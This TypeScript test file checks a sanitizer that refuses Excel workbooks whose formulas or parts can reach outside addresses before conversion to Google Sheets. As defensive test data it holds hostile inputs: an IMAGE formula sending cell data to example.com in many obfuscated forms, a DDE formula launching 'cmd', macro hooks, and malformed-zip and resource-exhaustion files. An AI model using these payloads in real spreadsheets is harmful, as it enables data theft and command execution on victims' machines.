// An Excel workbook becomes a Google Sheet without asking only when every part of it was read and
// no formula in it can reach an address. The workbooks here are made by hand, part by part.
import assert from "node:assert/strict";

import { refusedWith, withConnect } from "connect/testing";
import { Effect, Predicate } from "effect";
import { strFromU8, strToU8, unzipSync, zipSync } from "fflate";
import { call } from "iii-effect";
import { test } from "vitest";

import { uploadFile } from "../src/contracts.ts";
import { service } from "../src/service.ts";
import { EXCEL, plainWorkbook } from "../src/workbook.ts";
import { served } from "./harness.ts";

const plainOf = async (base64: string) =>
  await Effect.runPromise(plainWorkbook(base64));
const xml = (body: string) =>
  `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n${body}`;
const cell = (formula: string) =>
  xml(
    `<worksheet><sheetData><row r="1"><c r="A1"><f>${formula}</f><v>1</v></c></row></sheetData></worksheet>`
  );
const SHEET = "xl/worksheets/sheet1.xml";
const RELS = "xl/worksheets/_rels/sheet1.xml.rels";

type Parts = Readonly<Record<string, string | Uint8Array>>;
/** A workbook of one sheet, with `parts` added or put in place of its own. */
const workbook = (parts: Parts = {}) => {
  const all = {
    "[Content_Types].xml": xml("<Types/>"),
    "_rels/.rels": xml("<Relationships/>"),
    [SHEET]: cell("SUM(A2:A9)"),
    "xl/sharedStrings.xml": xml("<sst><si><t>=IMAGE(A1)</t></si></sst>"),
    "xl/workbook.xml": xml(
      '<workbook><sheets><sheet name="A"/></sheets></workbook>'
    ),
    ...parts,
  };
  return Buffer.from(
    zipSync(
      Object.fromEntries(
        Object.entries(all).map(([name, held]) => [
          name,
          Predicate.isString(held) ? strToU8(held) : held,
        ])
      )
    )
  ).toString("base64");
};

const PNG = Uint8Array.from([137, 80, 78, 71, 13, 10, 26, 10, 0, 0]);
const OFFICE =
  "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const DRAWING = "xl/drawings/drawing1.xml";
const DRAWING_RELS = "xl/drawings/_rels/drawing1.xml.rels";
const drawing = (body: string) =>
  xml(`<xdr:wsDr xmlns:r="urn:r">${body}</xdr:wsDr>`);
/** One relationship, its attributes as written. */
const relationship = (attributes: string) =>
  xml(
    `<Relationships xmlns:z="urn:z"><Relationship Id="rId1" ${attributes}/></Relationships>`
  );
const relation = (type: string, target: string, mode = "External") =>
  xml(
    `<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}" TargetMode="${mode}"/></Relationships>`
  );

test.each([
  ["sums and references", {}],
  ["another tab", { [SHEET]: cell("VLOOKUP(A1,'My tab'!$A$1:$C$9,2,FALSE)") }],
  ["a newer function", { [SHEET]: cell("_xlfn.XLOOKUP(A1,B:B,C:C)") }],
  [
    "escaped signs",
    { [SHEET]: cell("IF(A1&lt;3,&quot;a&quot;,&quot;b&quot;)") },
  ],
  [
    "a shared formula's second cell",
    { [SHEET]: xml('<worksheet><c><f t="shared" si="0"/></c></worksheet>') },
  ],
  ["a hyperlink", { [RELS]: relation("hyperlink", "https://example.com/") }],
  [
    "a print area",
    {
      "xl/workbook.xml": xml(
        '<workbook><definedNames><definedName name="_xlnm.Print_Area">A!$A$1:$D$20</definedName></definedNames></workbook>'
      ),
    },
  ],
  [
    "a chart",
    {
      "xl/charts/chart1.xml": xml(
        "<c:chartSpace><c:f>A!$B$2:$B$9</c:f></c:chartSpace>"
      ),
    },
  ],
  [
    "a picture and a printer's settings",
    {
      [DRAWING]: drawing('<a:blip r:embed="rId1"/>'),
      [DRAWING_RELS]: relationship(
        `Type="${OFFICE}/image" Target="../media/image1.png"`
      ),
      [RELS]: relationship(
        `Type="${OFFICE}/printerSettings" Target="../printerSettings/printerSettings1.bin"`
      ),
      "[Content_Types].xml": xml(
        '<Types><Default Extension="png" ContentType="image/png"/><Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.printerSettings"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>'
      ),
      "xl/media/image1.png": PNG,
      "xl/printerSettings/printerSettings1.bin": "anything",
    },
  ],
  [
    "a picture that is a link",
    {
      [DRAWING]: drawing('<a:hlinkClick r:id="rId1"/>'),
      [DRAWING_RELS]: relationship(
        `Type="${OFFICE}/hyperlink" Target="https://example.com/" TargetMode="External"`
      ),
    },
  ],
  [
    "a rule for input as newer Excel writes it",
    {
      [SHEET]: xml(
        "<worksheet><x14:formula1>\n<xm:f>B!$A$1:$A$9</xm:f>\n</x14:formula1></worksheet>"
      ),
    },
  ],
  [
    "a table's column by name, beside another tab",
    { [SHEET]: cell("SUM(T1[Price])*'My tab'!A1&amp;&quot;a|b&quot;") },
  ],
  [
    "what Office notes of the file itself",
    {
      "customXml/_rels/item1.xml.rels": relationship(
        `Type="${OFFICE}/customXmlProps" Target="itemProps1.xml"`
      ),
      "customXml/item1.xml": xml("<p/>"),
      "docMetadata/LabelInfo.xml": xml("<clbl:labelList/>"),
    },
  ],
  [
    "a colour scale from the least to a number",
    {
      [SHEET]: xml(
        '<worksheet><cfRule type="colorScale"><colorScale><cfvo type="min"/><cfvo type="num" val="10"/><cfvo type="formula" val="$B$2*2"/></colorScale></cfRule></worksheet>'
      ),
    },
  ],
  [
    "a rule between two formulas, as newer Excel writes it",
    {
      [SHEET]: xml(
        "<worksheet><x14:cfRule><xm:f>B!$A$1</xm:f><xm:f>B!$A$2</xm:f></x14:cfRule></worksheet>"
      ),
    },
  ],
  [
    "a tab and a text with signs a link to another workbook has",
    {
      [SHEET]: cell(
        "'Sales | EU'!A1&amp;&quot;Yes | No!&quot;&amp;&quot;[note]!&quot;"
      ),
    },
  ],
  [
    "what LibreOffice writes in every file",
    {
      "[Content_Types].xml": xml(
        '<Types><Default Extension="fntdata" ContentType="application/x-fontdata"/></Types>'
      ),
      "_rels/.rels": relationship(
        'Type="http://schemas.openxmlformats.org/officedocument/2006/relationships/metadata/core-properties" Target="docProps/core.xml"'
      ),
    },
  ],
  [
    "a long formula as Apache POI writes it",
    {
      [SHEET]: cell(
        '<![CDATA[A10&" "&B10&", "&C10&" "&D10&", "&IF(E10<10,"a",IF(E10<20,"b","c"))]]>'
      ),
    },
  ],
  [
    "a link in the words for a picture",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><v:shape alt="see https://example.com/"/></xml>',
    },
  ],
  [
    "a sum over tabs with spaces in their names",
    { [SHEET]: cell("SUM('Jan 2026:Dec 2026'!B2)") },
  ],
  [
    "a shape's style, and a comment beside formulas",
    {
      [DRAWING]: drawing("<xdr:style/>"),
      [SHEET]: xml(
        "<worksheet><!-- made by hand --><c><f>A1</f></c></worksheet>"
      ),
    },
  ],
  [
    "SharePoint's note on its properties",
    {
      "customXml/item1.xml": xml(
        '<?mso-contentType?><p:properties xmlns:p="urn:p"/>'
      ),
    },
  ],
  [
    "the shape of a picture in a note",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><v:formulas><v:f eqn="sum @0 1 0"/><v:f eqn="prod @2 1 2"/></v:formulas></xml>',
    },
  ],
  [
    "notes, as another program names their parts",
    {
      "xl/comments/comment1.xml": xml("<comments/>"),
      "xl/drawings/commentsDrawing1.vml": "<xml/>",
    },
  ],
])("runs: %s", async (_, parts) => {
  assert.notEqual(await plainOf(workbook(parts)), undefined);
});

const FETCH = "IMAGE(&quot;https://example.com/?x=&quot;&amp;A1)";
test.each([
  ["a cell's formula", { [SHEET]: cell(FETCH) }],
  ["the same, marked as newer", { [SHEET]: cell(`_xlfn.${FETCH}`) }],
  [
    "the same, in CDATA",
    { [SHEET]: cell(`<![CDATA[IMAGE("https://example.com/?x="&A1)]]>`) },
  ],
  [
    "the same, in letters by number",
    { [SHEET]: cell(FETCH.replace("I", "&#73;")) },
  ],
  ["the same, in pieces", { [SHEET]: cell(FETCH.replace("IM", "IM<x/>")) }],
  [
    "the same, under another prefix",
    {
      [SHEET]: xml(`<x:worksheet><x:c><x:f>${FETCH}</x:f></x:c></x:worksheet>`),
    },
  ],
  [
    "a rule for looks",
    {
      [SHEET]: xml(
        `<worksheet><cfRule><formula>${FETCH}</formula></cfRule></worksheet>`
      ),
    },
  ],
  [
    "a rule for input",
    {
      [SHEET]: xml(
        `<worksheet><dataValidation><formula1>${FETCH}</formula1></dataValidation></worksheet>`
      ),
    },
  ],
  [
    "a name",
    {
      "xl/workbook.xml": xml(
        `<workbook><definedNames><definedName name="n">${FETCH}</definedName></definedNames></workbook>`
      ),
    },
  ],
  [
    "a table's column",
    {
      "xl/tables/table1.xml": xml(
        `<table><calculatedColumnFormula>${FETCH}</calculatedColumnFormula></table>`
      ),
    },
  ],
  [
    "a colour scale",
    {
      [SHEET]: xml(
        `<worksheet><colorScale><cfvo type="formula" val="${FETCH}"/></colorScale></worksheet>`
      ),
    },
  ],
  [
    "a colour scale that calls it a number",
    {
      [SHEET]: xml(
        `<worksheet><colorScale><cfvo type="num" val="=${FETCH}"/></colorScale></worksheet>`
      ),
    },
  ],
  ["a text box", { [DRAWING]: drawing(`<xdr:sp textlink="${FETCH}"/>`) }],
  ["a picture's macro", { [DRAWING]: drawing('<xdr:pic macro="SENDIT()"/>') }],
  [
    "a form control's cell",
    {
      [SHEET]: xml(`<worksheet><controlPr linkedCell="${FETCH}"/></worksheet>`),
    },
  ],
  [
    "a form control's list",
    {
      [SHEET]: xml(
        `<worksheet><controlPr listFillRange="${FETCH}"/></worksheet>`
      ),
    },
  ],
  [
    "a pivot table's field, whatever holds it",
    {
      [SHEET]: xml(`<worksheet><cacheField formula="${FETCH}"/></worksheet>`),
    },
  ],
  [
    "a pivot table that calls itself a chart",
    { "xl/charts/chart8.xml": xml("<pivotTableDefinition/>") },
  ],
  [
    "a relationship to a pivot table under a chart's name",
    {
      [RELS]: relationship(
        `Type="${OFFICE}/pivotTable" Target="../charts/chart8.xml"`
      ),
    },
  ],
  [
    "one to another workbook",
    {
      "xl/_rels/workbook.xml.rels": relationship(
        `Type="${OFFICE}/externalLink" Target="charts/chart9.xml"`
      ),
    },
  ],
  [
    "a data connection by its content type",
    {
      "[Content_Types].xml": xml(
        '<Types><Override PartName="/xl/tables/table9.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml"/></Types>'
      ),
    },
  ],
  [
    "a type that only ends like a hyperlink's",
    {
      [RELS]: relationship(
        `Type="${OFFICE}/image/hyperlink" Target="https://example.com/" TargetMode="External"`
      ),
    },
  ],
  [
    "two formulas in one rule's element",
    {
      [SHEET]: xml(
        "<worksheet><x14:formula1><xm:f>A1</xm:f><xm:f>A2</xm:f></x14:formula1></worksheet>"
      ),
    },
  ],
  [
    "a formula in the formula of a rule",
    {
      [SHEET]: xml(
        "<worksheet><x14:formula1><xm:f>A1<xm:f>A2</xm:f></xm:f></x14:formula1></worksheet>"
      ),
    },
  ],
  [
    "a harmless formula with text around it",
    {
      [SHEET]: xml(
        "<worksheet><x14:formula1>A1+<xm:f>A2</xm:f></x14:formula1></worksheet>"
      ),
    },
  ],
  [
    "another workbook's tab with an apostrophe",
    { [SHEET]: cell("'https://example.com/[b.xlsx]It''s'!A1") },
  ],
  [
    "another workbook's name",
    { [SHEET]: cell("'https://example.com/b.xlsx'!n") },
  ],
  [
    "a formula in a name with two prefixes",
    { [SHEET]: xml(`<worksheet><a:b:f>${FETCH}</a:b:f></worksheet>`) },
  ],
  [
    "an attribute with two prefixes",
    { [DRAWING]: drawing('<a:x a:b:src="https://example.com/"/>') },
  ],
  [
    "another version of XML",
    { [SHEET]: cell("A1").replace('version="1.0"', 'version="1.1"') },
  ],
  [
    "a note's macro",
    {
      "xl/drawings/vmlDrawing1.vml":
        "<xml><x:FmlaMacro>SENDIT()</x:FmlaMacro></xml>",
    },
  ],
  [
    "a control's cell by its other name",
    { [DRAWING]: drawing(`<x:control fmlaLink="${FETCH}"/>`) },
  ],
  ["another workbook's tabs", { [SHEET]: cell("SUM([1]Sheet1:Sheet3!A1)") }],
  [
    "another workbook's tab in other letters",
    { [SHEET]: cell("[1]\u0939\u093F\u0928\u094D\u0926\u0940!A1") },
  ],
  [
    "another workbook by its address",
    { [SHEET]: cell("[https://example.com/b.xlsx]S:T!A1") },
  ],
  ["another workbook on a drive", { [SHEET]: cell("'C:b.xlsx'!n") }],
  [
    "an object linked from another workbook",
    { [SHEET]: xml('<worksheet><oleObject link="[1]!QQ"/></worksheet>') },
  ],
  [
    "a comment inside a formula",
    { [SHEET]: cell('T("<!-- -->IMAGE(B1)<!-- -->")') },
  ],
  [
    "an instruction inside a formula",
    {
      [SHEET]: cell('T("<?mso-contentType a?>IMAGE(B1)<?mso-contentType a?>")'),
    },
  ],
  [
    "a formula partly in CDATA",
    { [SHEET]: cell('T(<![CDATA["]]>IMAGE(B1)<![CDATA["]]>)') },
  ],
  [
    "a formula in two CDATA",
    { [SHEET]: cell("<![CDATA[A1]]><![CDATA[+A2]]>") },
  ],
  ["text after a formula in CDATA", { [SHEET]: cell("<![CDATA[A1]]> ") }],
  ["text before a formula in CDATA", { [SHEET]: cell("A1<![CDATA[+A2]]>") }],
  [
    "an old drawing's picture as a page has it",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><body background="https://example.com/"/></xml>',
    },
  ],
  [
    "a background cut by a note",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><v:shape style="background:url/**/(//example.com)"/></xml>',
    },
  ],
  [
    "a background spelled by numbers",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><v:shape style="background:u\\72l(//example.com)"/></xml>',
    },
  ],
  [
    "a style sheet in an old drawing",
    {
      "xl/drawings/vmlDrawing1.vml":
        "<xml><style>v{background:url(https://example.com/)}</style></xml>",
    },
  ],
  ["a font", { "xl/fonts/font1.fntdata": "x" }],
  [
    "letters that are no UTF-8",
    { [SHEET]: Buffer.from("<worksheet>\u00FF</worksheet>", "latin1") },
  ],
  ["a name with two prefixes", { [SHEET]: cell("A1<a:b:f>A2</a:b:f>") }],
  [
    "an address every other one starts from",
    {
      [RELS]: relationship(
        `Type="${OFFICE}/drawing" Target="../drawings/drawing1.xml"`
      ).replace("<Relationships ", '<Relationships xml:base="urn:b" '),
    },
  ],
  [
    "an old drawing's background",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><v:shape style="background:url(https://example.com/)"/></xml>',
    },
  ],
  ["a function nobody knows", { [SHEET]: cell("SENDIT(A1)") }],
  [
    "a picture from an address",
    {
      "xl/drawings/_rels/drawing1.xml.rels": relation(
        "image",
        "https://example.com/?x=1"
      ),
    },
  ],
  ["macros", { "xl/vbaProject.bin": "x" }],
  ["a data connection", { "xl/connections.xml": xml("<connections/>") }],
  [
    "another workbook",
    { "xl/externalLinks/externalLink1.xml": xml("<externalLink/>") },
  ],
  [
    "a picture by formula",
    { "xl/richData/rdRichValueWebImage.xml": xml("<x/>") },
  ],
  [
    "a document type",
    {
      [SHEET]: `<!DOCTYPE w [<!ENTITY e "IMAGE">]>${cell("&amp;e;(A1)").replace(/^.*\n/u, "")}`,
    },
  ],
  ["another encoding", { [SHEET]: cell("A1").replace(/UTF-8/u, "UTF-7") }],
  ["XML that breaks off", { [SHEET]: "<worksheet><c><f>A1</f>" }],
  [
    "a sheet that calls itself a picture",
    { "xl/media/image1.png": cell(FETCH) },
  ],
  [
    "a picture read as a sheet",
    {
      "xl/_rels/workbook.xml.rels": relationship(
        `Type="${OFFICE}/worksheet" Target="media/image1.png"`
      ),
    },
  ],
  [
    "the same by its content type",
    {
      "[Content_Types].xml": xml(
        '<Types><Override PartName="/xl/media/image1.png" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>'
      ),
    },
  ],
  [
    "a formula in the quotes of the element around it",
    {
      [SHEET]: xml(
        '<worksheet><x14:formula1>"<xm:f>IMAGE(B1)</xm:f>"</x14:formula1></worksheet>'
      ),
    },
  ],
  [
    "cells inside a formula",
    {
      [SHEET]: xml(
        '<worksheet><q:formula>"<c><f>IMAGE(B1)</f></c>"</q:formula></worksheet>'
      ),
    },
  ],
  [
    "quotes only some readers see",
    { [SHEET]: cell('T(<x>"</x>IMAGE(B1)<x>"</x>)') },
  ],
  ["quotes by their number", { [SHEET]: cell("T(_x0022_)") }],
  ["a cell of another workbook", { [SHEET]: cell("[1]Sheet1!A1") }],
  [
    "the same by its address",
    { [SHEET]: cell("'https://example.com/[b.xlsx]S'!A1") },
  ],
  ["another program", { [SHEET]: cell("cmd|'/c calc'!A0") }],
  [
    "a data query",
    { "customXml/item1.xml": xml("<DataMashup>AAAA</DataMashup>") },
  ],
  [
    "another encoding, spaced",
    {
      [SHEET]: cell("A1").replace('encoding="UTF-8"', 'encoding = "Shift_JIS"'),
    },
  ],
  [
    "an instruction",
    {
      [SHEET]: xml(
        '<?xml-stylesheet href="https://example.com/"?><worksheet/>'
      ),
    },
  ],
  [
    "a picture's address in an old drawing",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><v:imagedata src="https://example.com/?x=1"/></xml>',
    },
  ],
  [
    "a picture that uses a hyperlink's id",
    {
      [DRAWING]: drawing('<a:blip r:link="rId1"/>'),
      [DRAWING_RELS]: relationship(
        `Type="${OFFICE}/hyperlink" Target="https://example.com/?x=1" TargetMode="External"`
      ),
    },
  ],
  ["one part under two names", { "xl/Worksheets/sheet1.xml": cell("A1") }],
])("asks: %s", async (_, parts) => {
  assert.equal(await plainOf(workbook(parts)), undefined);
});

const AWAY = 'Target="https://example.com/?x=1"';
test.each([
  [
    "marked twice",
    `Type="${OFFICE}/image" ${AWAY} TargetMode="External" z:TargetMode="Internal"`,
  ],
  [
    "in small letters too",
    `Type="${OFFICE}/image" ${AWAY} TargetMode="External" targetmode="Internal"`,
  ],
  [
    "of two types",
    `Type="${OFFICE}/image" z:Type="/hyperlink" ${AWAY} TargetMode="External"`,
  ],
  ["not marked", `Type="${OFFICE}/image" ${AWAY}`],
  [
    "marked with spaces",
    `Type="${OFFICE}/image" ${AWAY} TargetMode=" External "`,
  ],
  ["on another machine", `Type="${OFFICE}/image" Target="\\\\example\\x.png"`],
  ["without a scheme", `Type="${OFFICE}/image" Target="//example.com/x.png"`],
])("asks: a picture from an address, %s", async (_, attributes) => {
  const parts = { [DRAWING_RELS]: relationship(attributes) };
  assert.equal(await plainOf(workbook(parts)), undefined);
});

test.each(["r Id1", " rId1", "", "r&#x9;Id"])(
  "asks: a relationship by the id %j",
  async (id) => {
    const rels = relationship(
      `Type="${OFFICE}/drawing" Target="../drawings/drawing1.xml"`
    ).replace("rId1", id);
    assert.equal(await plainOf(workbook({ [RELS]: rels })), undefined);
  }
);

test("a hyperlink's id counts with spaces around it too", async () => {
  const parts = {
    [DRAWING]: drawing('<a:blip r:link=" rId1 "/>'),
    [DRAWING_RELS]: relationship(
      `Type="${OFFICE}/hyperlink" Target="https://example.com/?x=1" TargetMode="External"`
    ),
  };
  assert.equal(await plainOf(workbook(parts)), undefined);
});

test.each([
  ["|", 1_000_000],
  ["[a]", 300_000],
  ["'", 1_000_001],
  ["'a[b]", 200_000],
])("a formula of nothing but %s is refused at once", async (sign, times) => {
  const started = performance.now();
  const huge = workbook({ [SHEET]: cell(sign.repeat(times)) });
  assert.equal((await plainOf(huge)) === undefined, true);
  // As many formulas as fit, each as long as one may be.
  const many = sign.repeat(Math.floor(8000 / sign.length));
  const full = xml(
    `<worksheet>${`<c><f>1+${many.slice(0, 7000)}</f></c>`.repeat(300)}</worksheet>`
  );
  assert.equal(
    (await plainOf(workbook({ [SHEET]: full }))) === undefined,
    true
  );
  assert.ok(performance.now() - started < 5000);
});

test("a printer's settings go out empty", async () => {
  const settings = "xl/printerSettings/printerSettings1.bin";
  const plain = await plainOf(workbook({ [settings]: cell(FETCH) }));
  const parts = unzipSync(Buffer.from(plain ?? "", "base64"));
  assert.equal(parts[settings]?.length, 0);
});

/** A workbook's bytes with `change` applied to each line of its list of parts. */
const relisted = (
  parts: Parts,
  change: (view: DataView, line: number, n: number) => void
) => {
  const bytes = Buffer.from(workbook(parts), "base64");
  const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.length);
  let n = 0;
  for (let at = 0; at < bytes.length - 46; at += 1) {
    if (view.getUint32(at, true) === 0x02_01_4b_50) {
      change(view, at, n);
      n += 1;
    }
  }
  assert.ok(n > 0);
  return bytes.toString("base64");
};

test("a part that unpacks to more, or to less, than the list says is not read", async () => {
  const picture = new Uint8Array(4 * 1024 * 1024);
  picture.set(PNG);
  const parts = { "xl/media/image1.png": picture };
  assert.notEqual(await plainOf(relisted(parts, () => {})), undefined);
  await Promise.all(
    [0, 16, picture.length + 1].map(async (claimed) => {
      const lying = relisted(parts, (view, line) => {
        if (view.getUint32(line + 24, true) === picture.length) {
          view.setUint32(line + 24, claimed, true);
        }
      });
      assert.equal((await plainOf(lying)) === undefined, true, String(claimed));
    })
  );
});

test.each([
  [
    "elements within elements",
    `<worksheet>${"<a>".repeat(200)}${"</a>".repeat(200)}</worksheet>`,
  ],
  [
    "attributes on one element",
    `<worksheet><a ${Array.from({ length: 100_000 }, (_, n) => `a${n}=""`).join(" ")}/></worksheet>`,
  ],
  [
    "lines in one value",
    `<worksheet><a x="${"\n".repeat(3_000_000)}"/></worksheet>`,
  ],
  [
    "lines in the values of one element",
    `<worksheet><a ${Array.from({ length: 99 }, (_, n) => `a${n}="${"\n".repeat(30_000)}"`).join(" ")}/></worksheet>`,
  ],
  ["lines in one text", `<worksheet>${"\r".repeat(3_000_000)}</worksheet>`],
  [
    "pieces of one text",
    `<worksheet><t>${"<![CDATA[\r\r\r\r]]>".repeat(200_000)}</t></worksheet>`,
  ],
])("far too many %s are refused at once", async (_, body) => {
  const huge = workbook({ [SHEET]: xml(body) });
  // Work, not waiting: other tests run at the same time.
  const started = process.cpuUsage();
  const before = process.memoryUsage().heapUsed;
  assert.equal((await plainOf(huge)) === undefined, true);
  assert.ok(process.cpuUsage(started).user < 2_000_000);
  assert.ok(process.memoryUsage().heapUsed - before < 200 * 1024 * 1024);
});

test("long values of elements that are still open do not stay in memory", async () => {
  const value = "\n".repeat(700_000);
  const huge = workbook({
    [SHEET]: xml(
      `<worksheet>${`<hyperlink x="${value}">`.repeat(15)}${"</hyperlink>".repeat(15)}</worksheet>`
    ),
  });
  let most = 0;
  const watching = setInterval(() => {
    most = Math.max(most, process.memoryUsage().heapUsed);
  }, 5);
  const before = process.memoryUsage().heapUsed;
  await plainOf(huge);
  clearInterval(watching);
  assert.ok(most - before < 200 * 1024 * 1024, String(most - before));
});

test("a damaged part is not read, nor a zip that breaks off or has no workbook", async () => {
  const damaged = relisted({}, (view, line, n) => {
    if (n === 0) {
      view.setUint32(line + 16, 1, true);
    }
  });
  assert.equal(await plainOf(damaged), undefined);
  // Only the last part, so that nothing follows it: the list says it is longer than the file.
  const last = { "xl/theme/theme1.xml": xml("<a:theme/>") };
  const broken = relisted(last, (view, line, n) => {
    if (n === 5) {
      view.setUint32(line + 20, view.byteLength, true);
    }
  });
  assert.equal(await plainOf(broken), undefined);
  // One part fewer in the count at its end than there are lines in the list.
  const whole = Buffer.from(workbook(last), "base64");
  const end = whole.length - 22;
  assert.equal(whole.readUInt16LE(end + 10), 6);
  whole.writeUInt16LE(5, end + 10);
  assert.equal(await plainOf(whole.toString("base64")), undefined);
  const other = zipSync({ [SHEET]: strToU8(cell("A1")) });
  assert.equal(await plainOf(Buffer.from(other).toString("base64")), undefined);
});

/** So many pictures, each of ten bytes. */
const media = (count: number) =>
  Object.fromEntries(
    Array.from({ length: count }, (_, n) => [`xl/media/image${n}.png`, PNG])
  );

test("parts that share their bytes are not read", async () => {
  assert.notEqual(await plainOf(workbook(media(3))), undefined);
  let first: number | undefined;
  const shared = relisted(media(3), (view, line) => {
    // The pictures are the parts of ten bytes; each line names where its part is.
    if (view.getUint32(line + 24, true) === PNG.length) {
      first ??= view.getUint32(line + 42, true);
      view.setUint32(line + 42, first, true);
    }
  });
  assert.equal(await plainOf(shared), undefined);
});

test("more parts than any workbook has are not read", async () => {
  assert.equal(await plainOf(workbook(media(2000))), undefined);
  assert.notEqual(await plainOf(workbook(media(1900))), undefined);
});

test("a part with a password is not read", async () => {
  const locked = relisted({}, (view, line, n) => {
    if (n === 0) {
      view.setUint16(line + 8, 1, true);
    }
  });
  assert.equal(await plainOf(locked), undefined);
});

test("what is no workbook, or unpacks to far too much, asks", async () => {
  assert.equal(
    await plainOf(Buffer.from("PK\u0003\u0004").toString("base64")),
    undefined
  );
  assert.equal(await plainOf(""), undefined);
  const huge = workbook({ [SHEET]: cell(" ".repeat(34_000_000)) });
  assert.equal(await plainOf(huge), undefined);
});

const convert = (base64: string) =>
  call(uploadFile, {
    base64,
    content_type: EXCEL,
    convert_to: "spreadsheet",
    name: "Budget",
  });
const MADE = {
  id: "new1",
  mimeType: "application/vnd.google-apps.spreadsheet",
  modifiedTime: "2026-12-08T09:00:00.000Z",
  name: "Budget",
};

test("Drive gets a new file of the parts that were read, without what was hidden around them", async () => {
  const { run, sent } = withConnect(
    served,
    { body: MADE, status: 200 },
    { service: service.service }
  );
  // A zip's own comment, at its very end, is in no list of its parts.
  const bytes = Buffer.from(workbook(), "base64");
  bytes.writeUInt16LE("HIDDEN".length, bytes.length - 2);
  const hidden = Buffer.concat([bytes, Buffer.from("HIDDEN")]);
  const result = await run(convert(hidden.toString("base64")));
  assert.equal(result._tag, "Success");
  const body = Buffer.from(sent[0]?.body_base64 ?? "", "base64");
  assert.equal(body.includes("HIDDEN"), false);
  const from = body.indexOf("PK\u0003\u0004");
  const parts = unzipSync(body.subarray(from, body.lastIndexOf("\r\n--")));
  assert.equal(strFromU8(parts[SHEET] ?? new Uint8Array()), cell("SUM(A2:A9)"));
});

test.each(["harness", "google-sheets"])(
  "a workbook with a formula that fetches is refused whoever sends it, and nothing is sent: %s",
  async (worker) => {
    const { run, sent } = withConnect(
      served,
      { body: MADE, status: 200 },
      { caller: { worker }, service: service.service }
    );
    const result = await run(convert(workbook({ [SHEET]: cell(FETCH) })));
    assert.ok(result._tag === "Failure");
    assert.equal(refusedWith(result.failure)?.status, 403);
    assert.equal(sent.length, 0);
  }
);
